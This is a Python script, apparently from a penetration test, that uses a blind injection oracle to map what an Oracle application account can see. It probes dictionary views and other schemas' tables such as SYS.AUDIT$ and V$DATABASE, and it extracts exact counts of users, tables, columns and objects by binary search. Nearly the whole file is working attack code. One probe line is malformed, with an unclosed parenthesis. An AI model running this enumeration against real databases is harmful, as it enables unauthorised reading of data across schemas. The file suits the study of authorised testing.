"""Границы видимости учётной записи приложения (F-14, канал C).

У приложения есть привилегия SELECT ANY TABLE. Значит слепой канал читает
не только собственную схему (62 таблицы), но и чужие. Проверяем, что
реально видно, и снимаем точные счётчики.

    python3 probe_scope.py
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import truth  # noqa: E402

OUT = '/vercel/share/v0-project/data/grp/scope2.json'

EXISTS_PROBES = [
    ('своя схема: USER_TABLES', "EXISTS(SELECT 1 FROM USER_TABLES)"),
    ('все схемы: ALL_TABLES', "EXISTS(SELECT 1 FROM ALL_TABLES)"),
    ('все пользователи: ALL_USERS', "EXISTS(SELECT 1 FROM ALL_USERS)"),
    ('все объекты: ALL_OBJECTS', "EXISTS(SELECT 1 FROM ALL_OBJECTS)"),
    ('все исходники: ALL_SOURCE', "EXISTS(SELECT 1 FROM ALL_SOURCE)"),
    ('словарь DBA_TABLES', "EXISTS(SELECT 1 FROM DBA_TABLES)"),
    ('словарь V$DATABASE', "EXISTS(SELECT 1 FROM V$DATABASE)"),
    ('чужая схема: SYS.DUAL', "EXISTS(SELECT 1 FROM SYS.DUAL)"),
    ('чужая схема: SYS.AUDIT$', "EXISTS(SELECT 1 FROM SYS.AUDIT$)"),
    ('чужая схема: SYSTEM.', "EXISTS(SELECT 1 FROM SYSTEM.USER$"),
]


def count_of(expr, hi):
    """Точный COUNT(*) двоичным поиском через BETWEEN (символ > фильтруется)."""
    lo = 0
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if truth('(%s) BETWEEN %d AND %d' % (expr, mid, hi)):
            lo = mid
        else:
            hi = mid - 1
    return lo


def main():
    out = {'exists': {}, 'counts': {}}
    for label, cond in EXISTS_PROBES:
        res = truth(cond)
        out['exists'][label] = res
        print('%-32s %s' % (label, 'есть' if res else 'нет'))
    for label, expr, hi in [
        ('ALL_USERS (схемы)', 'SELECT COUNT(*) FROM ALL_USERS', 200),
        ('ALL_TABLES (таблицы всех схем)', 'SELECT COUNT(*) FROM ALL_TABLES', 20000),
        ('ALL_TAB_COLUMNS (колонки всех схем)', 'SELECT COUNT(*) FROM ALL_TAB_COLUMNS', 400000),
        ('ALL_OBJECTS (объекты всех схем)', 'SELECT COUNT(*) FROM ALL_OBJECTS', 400000),
    ]:
        value = count_of(expr, hi)
        out['counts'][label] = value
        print('%-36s %d' % (label, value))
    with open(OUT, 'w') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('сохранено: %s' % OUT)


if __name__ == '__main__':
    main()
